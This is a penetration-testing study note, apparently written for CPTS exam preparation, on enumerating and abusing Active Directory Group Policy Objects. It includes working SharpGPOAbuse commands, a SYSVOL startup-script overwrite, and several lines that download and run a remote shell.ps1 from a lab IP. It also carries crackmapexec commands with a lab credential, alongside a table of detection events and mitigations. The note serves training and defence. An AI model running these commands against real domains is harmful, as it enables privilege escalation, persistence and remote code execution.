# GPO Enums
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ QREF_HUB]]

`
---
tags:
  - cpts
  - penetration-testing
  - "Active Directory"
  - "GPO Abuse"
date: "2026-09-01"
status: complete
difficulty: intermediate
---

# Group Policy Object (GPO) Enumeration & Abuse

> **🎯 Objective:** Understand and apply techniques to identify and exploit misconfigured Group Policy Objects (GPOs) for privilege escalation, persistence, and lateral movement.

---

## 📋 Overview

This section covers the enumeration and exploitation of Group Policy Objects (GPOs) in an Active Directory environment. GPOs are used to centrally manage settings, but misconfigured permissions (ACLs) or writable execution paths can lead to full domain compromise.

**Key Concepts:**
- GPO ACLs and Permissions (Who can edit the GPO?)
- SYSVOL Share & Hidden Code Execution Paths (Who can edit the scripts the GPO runs?)
- PowerView & `gpresult` Enumeration
- Weaponization via SharpGPOAbuse

---

## 🔍 Phase 1: Discovery & Enumeration

### Initial Reconnaissance (PowerView)
```powershell
# Get all GPOs in the domain
Get-DomainGPO | Select-Object displayname

# Get GPOs applied to a SPECIFIC computer (Crucial for targeting)
Get-DomainGPO -ComputerName WS01 | Select-Object displayname
```

### Built-in Enumeration (No Tools Required)
```cmd
# Summary of applied GPOs on a remote machine
gpresult /r /S WS01

# Detailed HTML report of applied GPOs
gpresult /h gpo_report.html
```

### High-Value Targets to Search For (SYSVOL)

| Folder / Artifact | Why It Matters |
|---|---|
| `Machine\Scripts\Startup` | Runs as **SYSTEM** on computer boot |
| `Machine\Scripts\Shutdown` | Runs as **SYSTEM** on computer shutdown |
| `User\Scripts\Logon` | Runs as the **User** on login |
| `User\Scripts\Logoff` | Runs as the **User** on logout |
| `Machine\Applications` | MSI installers (can be swapped if share is writable) |
| `Preferences\Groups.xml` | Legacy Local Admin passwords (cpassword/GPP) |

> [!TIP] Keyword Search Strategy in SYSVOL
> Always check the permissions of scripts referenced by GPOs. If a GPO runs a `.bat` or `.ps1` file from a network share, check if "Domain Users" or "Authenticated Users" have **Write** access to that specific file. Automated tools often miss this!

---

## 💥 Phase 2: Vulnerability Identification

### Common Findings Matrix

| Finding | Impact | Severity |
|---|---|---|
| Non-Admin has `WriteProperty` / `GenericAll` over GPO | Full control over GPO settings (Add Local Admins, Scheduled Tasks) | Critical |
| Non-Admin has Write access to GPO Startup/Logon Script | Arbitrary Code Execution as SYSTEM or Target User on all affected machines | Critical |
| Non-Admin has Write access to GPO Software Installation Share | MSI Hijacking (Install backdoored software domain-wide) | High |
| Missing Security GPOs on specific OUs | Bypassing AppLocker, Defender, or LAPS | Medium |

### GPO ACL Misconfiguration Checklist
- [ ] Identify GPO GUID and Name
- [ ] Check GPO Object ACLs for Write/Modify rights
- [ ] Locate GPO folder in SYSVOL (`\\inlanefreight.local\SYSVOL\inlanefreight.local\Policies\<GUID>`)
- [ ] Check ACLs on all `.bat`, `.ps1`, `.vbs`, and `.exe` files inside the GPO folder

### The "Find Anything Writable" Command
```powershell
Get-DomainGPO | Get-ObjectAcl | 
    Where-Object { 
        $_.ActiveDirectoryRights -match "WriteProperty|WriteDacl|WriteOwner|GenericAll" -and 
        $_.SecurityIdentifier -notmatch "S-1-5-32-544|S-1-5-18|S-1-5-21.*-512" # Filters out Domain/Enterprise Admins
    } | 
    Select-Object ObjectDN, IdentityReference, ActiveDirectoryRights
```

---

## ⚔️ Phase 3: Exploitation

### Attack Vector 1: Direct GPO Abuse (SharpGPOAbuse)
*⚠️ Must be run from a domain-joined machine as the user who has the rights to edit the GPO.*

```cmd
# 1. Add a Local Admin (Most Common)
SharpGPOAbuse.exe --AddLocalAdmin --UserAccount forend --GPOName "<Target_GPO_Name>"

# 2. Create a Scheduled Task (Immediate Code Exec / Reverse Shell)
SharpGPOAbuse.exe --AddScheduledTask --TaskName "Backdoor" --Command "C:\Windows\System32\cmd.exe" --Arguments "/c powershell -ep bypass -c IEX(New-Object Net.WebClient).DownloadString('http://172.16.5.200/shell.ps1')" --GPOName "<Target_GPO_Name>"

# 3. Add a Computer Startup Script
SharpGPOAbuse.exe --AddComputerScript --ScriptName "backdoor.bat" --ScriptContents "powershell -ep bypass -c IEX(New-Object Net.WebClient).DownloadString('http://172.16.5.200/shell.ps1')" --GPOName "<Target_GPO_Name>"
```

### Attack Vector 2: SYSVOL Script Overwrite (Hidden Path)
If you don't have rights to edit the GPO object, but you have write access to the script it executes:
```powershell
# Overwrite the legitimate startup script with a malicious one
echo "powershell -ep bypass -c IEX(New-Object Net.WebClient).DownloadString('http://172.16.5.200/shell.ps1')" > \\inlanefreight.local\SYSVOL\inlanefreight.local\Policies\{<GPO_GUID>}\Machine\Scripts\Startup\legit_script.bat
```

---

## 🧠 Phase 4: Post-Exploitation

### Triggering the GPO Update
By default, GPOs refresh every 90 minutes. 
```cmd
# Force update (WARNING: Generates Event Logs and is noisy)
gpupdate /force
```

### Lateral Movement
Once the GPO applies and you are a local admin (or have a SYSTEM shell), use standard lateral movement techniques:
```bash
# Check local admin access across the domain
crackmapexec smb <TARGET_SUBNET>/24 -u forend -p 'Klmcargo2' --local-auth

# Execute commands via WMI/WinRM
crackmapexec winrm 172.16.5.25 -u forend -p 'Klmcargo2' -x "whoami"
```

---

## 🗺️ Exam Mental Model

```text
GPO Abuse -> Enumerate GPOs -> Check ACLs & SYSVOL Scripts -> Exploit (Modify GPO or Overwrite Script) -> Wait for Policy Refresh (or gpupdate) -> Lateral Movement/PrivEsc
```

> [!SUCCESS] GPO Abuse Rule of Thumb
> Automated tools (like BloodHound) check if the **GPO Object** is writable. They often miss if the **Scripts/Executables** the GPO references in SYSVOL are writable. Always check the SYSVOL folder manually!

---

## 🛡️ Defensive Perspective

| Attack | Detection | Mitigation |
|---|---|---|
| GPO Modification (SharpGPOAbuse) | Event ID 5136 (Directory object modified), Event ID 4739 (Group Policy changed) | Strict ACLs on GPOs, Least Privilege, Tiered Administration |
| SYSVOL Script Overwrite | Sysmon Event ID 11 (File Create) in SYSVOL, File Integrity Monitoring (FIM) | Restrict write access to SYSVOL, use code signing for scripts |
| Scheduled Task Injection | Event ID 4698 (Scheduled task created), Event ID 106 (Task registered) | Monitor GPO Scheduled Task creation, restrict GPO editing rights |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. GPO abuse doesn't always require editing the GPO itself; overwriting a writable script in SYSVOL referenced by the GPO is a highly effective "hidden" path.
> 2. `gpupdate /force` is noisy and generates logs; in a real engagement, it is often safer to wait the 90-minute refresh cycle unless immediate access is required.
> 3. Always verify the **scope** of the GPO before exploiting. Applying a malicious Local Admin GPO to the "Domain Controllers" OU or the entire domain is incredibly loud and dangerous.

---

## 🔗 Related Topics

- [[📜 13_ACL_Abuse]]
- [[🍘 CrackMapExec-Flow]]
- [[🔏 Persistence]]
- **SYSVOL / GPP enumeration**

---

## 🧪 Practice

- [ ] HTB Academy: Active Directory Enumeration & Attacks (GPO Section)
- [ ] HTB Machine: Forest (GPO / ACL focus)
- [ ] HTB Machine: Active (GPP Passwords in SYSVOL)
- [ ] Replicate SharpGPOAbuse locally in a test AD environment

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ QREF_HUB]]  ·  Manual home → [[README]]

